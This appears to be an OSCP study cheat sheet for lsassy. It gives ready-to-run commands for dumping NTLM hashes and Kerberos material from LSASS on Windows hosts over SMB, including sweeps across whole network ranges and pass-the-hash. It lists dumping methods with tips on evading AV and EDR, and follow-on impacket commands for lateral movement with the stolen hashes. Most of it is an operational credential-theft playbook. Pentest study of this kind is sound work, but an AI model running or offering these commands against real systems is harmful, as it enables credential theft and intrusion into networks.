# lsassy

## When

You have local admin credentials on a Windows host and want to dump LSASS remotely, from Kali, without uploading a binary by hand.

## Goal

Extract NTLM hashes and Kerberos material from `lsass.exe` over SMB, then reuse them for lateral movement.

## Usage

```shell
lsassy -u <user> -p '<pass>' -d <domain> <ip>
```

> The account must be **local admin** on the target. The output lists the users found in LSASS with their NTLM hash.

```shell
lsassy -u <user> -H <ntlm> -d <domain> <ip>
```

> Same with an NTLM hash instead of a password (pass-the-hash).

```shell
lsassy -u <user> -p '<pass>' -d <domain> <range>
```

> Accepts a CIDR or a file with `-f targets.txt`. Useful to sweep the whole range with one credential.

### Output

```shell
lsassy -u <user> -p '<pass>' -d <domain> <ip> -o json
lsassy -u <user> -p '<pass>' -d <domain> <ip> -o pretty
```

> `json` is easier to parse, `pretty` is easier to read. Default is a compact table.

## Dumping methods

```shell
lsassy -u <user> -p '<pass>' -d <domain> <ip> -m comsvcs
```

> `-m` selects the technique. If the default fails, try another one: AV and EDR block different methods.

| Method | Note |
| --- | --- |
| `comsvcs` | built-in `comsvcs.dll` via rundll32, no upload |
| `comsvcs_stealth` | same, with a less obvious command line |
| `procdump` | uses a `procdump.exe` you provide |
| `procdump_embedded` | ships procdump inside lsassy |
| `dumpert` | Dumpert, often bypasses AV |
| `nanodump` | modern dumper, good against EDR |
| `mirrordump` | uses a memory mirror, no file on disk |
| `wer` | abuses Windows Error Reporting |
| `sqldumper` | abuses `sqldumper.exe` |
| `silentprocessexit` | abuses Silent Process Exit |
| `dllinject` | injects a DLL into LSASS |
| `ppldump` | for protected processes, needs a driver |
| `EDRSandBlast` | patches EDR hooks, advanced |

> Start with `comsvcs`: it needs no upload. If it is blocked, move to `dumpert` or `nanodump`. The `ppl` and `EDRSandBlast` methods are beyond OSCP+ scope.

## Useful flags

```text
-u <user>            username
-p '<pass>'          password
-H <ntlm>            NTLM hash
-d <domain>          domain
-m <method>          dumping method
-o json|pretty       output format
-f <file>            file with targets
--timeout <sec>      per-host timeout
--threads <n>        parallel hosts
-k                   use Kerberos (ccache)
```

> `-k` reads the ticket from `KRB5CCNAME`: useful after a pass-the-ticket, when NTLM is disabled.

## From NetExec

```shell
nxc smb <ip> -u <user> -p '<pass>' -M lsassy
```

> Same technique through the NetExec module. Faster to type, fewer options than the standalone tool.

## After the dump

```shell
impacket-wmiexec -hashes :<ntlm> <domain>/<user>@<ip>
impacket-getTGT <domain>/<user> -hashes :<ntlm> -dc-ip <dc-ip>
```

> Pass-the-hash or overpass-the-hash with what you extracted. See [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Pass the Hash|Pass the Hash]].

## Next

| Finding | Go to |
| --- | --- |
| NTLM hash | [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Pass the Hash\|Pass the Hash]] |
| Domain Admin hash | dump the DC, read `proof.txt` |
| All methods blocked | [[OSCP/TTP/🗄️ Active Directory/Credential Access/LSASS\|LSASS]] for local alternatives |
| Need to parse a dump | [[pypykatz\|pypykatz]] |

## Related

- [[OSCP/TTP/🗄️ Active Directory/Credential Access/LSASS|LSASS]]
- [[pypykatz|pypykatz]]
- [[OSCP/TTP/🛰️ Network Services/Service Enumeration & Attacks/139,445 SMB/Tools/NetExec|nxc]]
- [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Pass the Hash|Pass the Hash]]

## References

- https://github.com/login-securite/lsassy
